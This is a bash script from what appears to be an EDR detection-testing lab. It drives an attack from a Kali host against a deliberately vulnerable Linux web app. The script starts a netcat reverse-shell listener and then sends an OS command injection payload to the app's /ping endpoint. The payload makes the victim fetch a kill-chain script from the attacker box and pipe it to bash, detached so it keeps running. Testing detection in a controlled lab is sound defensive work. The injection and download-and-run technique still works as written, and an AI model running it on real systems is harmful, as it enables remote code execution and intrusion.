#!/usr/bin/env bash
# =============================================================================
# detonate.sh — fire the Linux EDR kill chain from Kali via a single exploit.
# =============================================================================
# ONE leg (unlike the Windows 3-leg): an OS command injection on the vuln web
# app (LabDiagWeb :8080, python3) pulls + runs chain_linux.sh. Because the
# payload is delivered THROUGH the exploited app, Cortex causality roots at
# python3 -> svc_web -> root (via the SUID find GTFObin), NOT at the SSM agent.
#
# The injected command is DETACHED (setsid nohup ... </dev/null &) so the chain
# survives the app's 20s subprocess timeout and runs to completion in its own
# session. A reverse-shell listener (nc :4444) is started on Kali first so the
# chain's P3 revshell connects back.
#
# PREREQ:
#   - aws sso login --profile AWSAdministratorAccess-059865586885
#   - Kali /root/www/chain_linux.sh present; payload server on :80 (python3 -m http.server 80)
#   - SG: Kali->linux 8080 ; linux->Kali 80 (payload pull) + 4444 (reverse shell)
#   - linux vuln app running (setup_linux_victim.sh); Cortex agent enrolled, detect mode
#
# USAGE:   ./detonate.sh
# SANDBOX / DEMO ONLY. Run only against the lab you control.
# =============================================================================
set -euo pipefail
HERE="$(cd "$(dirname "$0")" && pwd)"
# shellcheck disable=SC1091
source "$HERE/env.txt"
SSM="$HERE/ssmrun.sh"

echo "DETONATION_START_UTC=$(date -u +%Y-%m-%dT%H:%M:%SZ)  (use for Cortex creation_time window)"

# Kali-side detonation script (runs on the attacker box).
cat > /tmp/ledr_detonate.sh <<EOF
set -x
KALI=$KALI_IP
LINUX=$LINUX_IP

echo '########## reverse-shell listener (auto-exits after 60s) ##########'
pkill -f 'nc -lvnp 4444' 2>/dev/null || true
nohup timeout 60 nc -lvnp 4444 > /root/revshell.log 2>&1 &
sleep 2
echo "nc listening on 4444"

echo '########## LEG: OS command injection -> chain_linux.sh (P0-P8) ##########'
# ';' chains a new command after the ping; setsid+nohup detaches it so it
# outlives the app's 20s subprocess timeout and runs the full kill chain.
PAYLOAD='127.0.0.1 ; setsid nohup bash -c "curl -s http://\$KALI/chain_linux.sh | bash" >/tmp/labchain.log 2>&1 </dev/null &'
curl -s --max-time 25 --get --data-urlencode "host=\$PAYLOAD" "http://\$LINUX:8080/ping" \\
  -o /dev/null -w "chain injection => %{http_code} (200 expected; chain runs detached)\n" || echo "curl exit"
echo "detonation fired; chain runs in background (see /tmp/labchain.log on the victim)"
EOF

"$SSM" "$KALI_ID" AWS-RunShellScript /tmp/ledr_detonate.sh

echo
echo "Detonation fired. Wait ~5 min (Linux Analytics BIOCs can lag 10-30 min), then:"
echo "  START=<DETONATION_START_UTC -1min> END=<+30min> \\"
echo "    /Users/bechong/Documents/github/sirius/backend/.venv/bin/python verify_cortex.py"
